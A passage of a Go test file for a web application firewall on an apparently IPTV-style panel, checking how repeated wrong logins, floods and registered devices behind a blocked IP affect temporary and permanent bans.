		if banExp(ip) != permBan {
			t.Fatalf("an attack during a %s block was not banned permanently", why)
		}
	}
}

// the panel's ban list: ttl -1 = permanent, with its reason
func TestBanSnapshotPermanent(t *testing.T) {
	defer wafClear("198.51.100.90", "198.51.100.91")
	repMu.Lock()
	saved, savedWhy := bans, banWhy
	repMu.Unlock()
	defer func() { repMu.Lock(); bans, banWhy = saved, savedWhy; repMu.Unlock() }()
	handleMsg([]byte(`{"t":"bans","v":[{"ip":"198.51.100.90","ttl":-1,"reason":"sqli"},{"ip":"198.51.100.91","ttl":120,"reason":"bruteforce"}]}`))
	repMu.RLock()
	p, tmp, why := bans["198.51.100.90"], bans["198.51.100.91"], banWhy["198.51.100.91"]
	repMu.RUnlock()
	if p != permBan || tmp >= permBan || tmp < time.Now().Unix()+100 || why != "bruteforce" {
		t.Fatalf("snapshot: %d %d %q", p, tmp, why)
	}
}

func wafTestLines(t *testing.T, ls ...*rLine) {
	repMu.Lock()
	old := rep
	r := newReplica()
	for _, l := range ls {
		r.Lines[l.ID] = l
	}
	r.reindex()
	rep = r
	repMu.Unlock()
	t.Cleanup(func() { repMu.Lock(); rep = old; repMu.Unlock() })
}

// many customers behind one blocked IP (a mobile operator, a hotel): their valid logins are refused but never make the ban
// permanent; wrong ones still do
func TestWafValidLoginsNeverCount(t *testing.T) {
	wafSetFor(t)
	var ls []*rLine
	for i := 1; i <= 8; i++ {
		ls = append(ls, &rLine{ID: int64(i), U: "Cust" + strconv.Itoa(i), P: "pw" + strconv.Itoa(i), En: true})
	}
	wafTestLines(t, ls...)
	ip := "198.51.100.76"
	defer wafClear(ip)
	handleMsg([]byte(`{"t":"ban","ip":"198.51.100.76","ttl":300,"why":"bruteforce"}`))
	for i := 1; i <= 8; i++ {
		n := strconv.Itoa(i)
		for _, u := range []string{"/player_api.php?username=cust" + n + "&password=pw" + n, "/live/Cust" + n + "/pw" + n + "/1.ts"} {
			w := httptest.NewRecorder()
			if !wafStop(w, wafReq("GET", u, "TiviMate", nil, ""), ip) || w.Code != 403 {
				t.Fatalf("blocked IP served %s", u)
			}
		}
	}
	if banExp(ip) >= permBan {
		t.Fatal("valid customers behind a blocked IP made the ban permanent")
	}
	for i := 1; i <= 5; i++ {
		wafStop(httptest.NewRecorder(), wafReq("GET", "/player_api.php?username=cust1&password=guess"+strconv.Itoa(i), "", nil, ""), ip)
		if perm := banExp(ip) == permBan; perm != (i == 5) {
			t.Fatalf("after %d wrong logins permanent=%v", i, perm)
		}
	}
}

// panel unreachable (load balancer alone): an app repeating its old password is never blocked, a flood or a guess is
func TestLocalAuthFailDistinct(t *testing.T) {
	setMu.Lock()
	old := set
	set = wafTestSettings()
	set.AuthFloodLimit, set.AuthFloodSeconds, set.BanMinutes = 5, 60, 5
	setMu.Unlock()
	a, b := "198.51.100.93", "198.51.100.94"
	defer func() {
		setMu.Lock()
		set = old
		setMu.Unlock()
		repMu.Lock()
		delete(bans, a)
		delete(bans, b)
		repMu.Unlock()
	}()
	for i := 0; i < 49; i++ {
		localAuthFail(a, "old\x00pass")
	}
	if isBanned(a) {
		t.Fatal("an app repeating its old password was blocked")
	}
	localAuthFail(a, "old\x00pass")
	if !isBanned(a) {
		t.Fatal("a real flood (10x the limit) was not blocked")
	}
	for i := 0; i < 4; i++ {
		localAuthFail(b, "u"+strconv.Itoa(i)+"\x00p")
	}
	if isBanned(b) {
		t.Fatal("blocked before 5 different wrong logins")
	}
	localAuthFail(b, "u9\x00p")
	if !isBanned(b) {
		t.Fatal("5 different wrong logins not blocked")
	}
}

// main server (no local copy): the panel says which logins are real; a registered box behind the blocked IP never counts
func TestWafMainServerAsksPanel(t *testing.T) {
	wafSetFor(t)
	repMu.Lock()
	rep = nil
	repMu.Unlock()
	loginCheck = func(kind, a, b string) bool {
		return kind == "line" && a == "real" && b == "pw" || kind == "mac" && a == "00:1a:79:aa:bb:cc"
	}
	ip := "198.51.100.77"
	defer wafClear(ip)
	handleMsg([]byte(`{"t":"ban","ip":"198.51.100.77","ttl":300,"why":"bruteforce"}`))
	for i := 0; i < 8; i++ {
		wafStop(httptest.NewRecorder(), wafReq("GET", "/player_api.php?username=real&password=pw&action=get_live_streams&i="+strconv.Itoa(i), "", nil, ""), ip)
		wafStop(httptest.NewRecorder(), wafReq("GET", "/portal.php?type=stb&action=handshake&r="+strconv.Itoa(i), "MAG250", map[string]string{"Cookie": "mac=00%3A1A%3A79%3AAA%3ABB%3ACC"}, ""), ip)
	}
	for i := 1; i <= 4; i++ {
		wafStop(httptest.NewRecorder(), wafReq("GET", "/player_api.php?username=real&password=bad"+strconv.Itoa(i), "", nil, ""), ip)
	}
	if banExp(ip) >= permBan {
		t.Fatal("real logins or a registered box counted towards a permanent ban")
	}
	wafStop(httptest.NewRecorder(), wafReq("GET", "/player_api.php?username=real&password=bad5", "", nil, ""), ip)
	if banExp(ip) != permBan {
		t.Fatal("5 wrong logins while blocked on the main server did not ban permanently")
	}
}
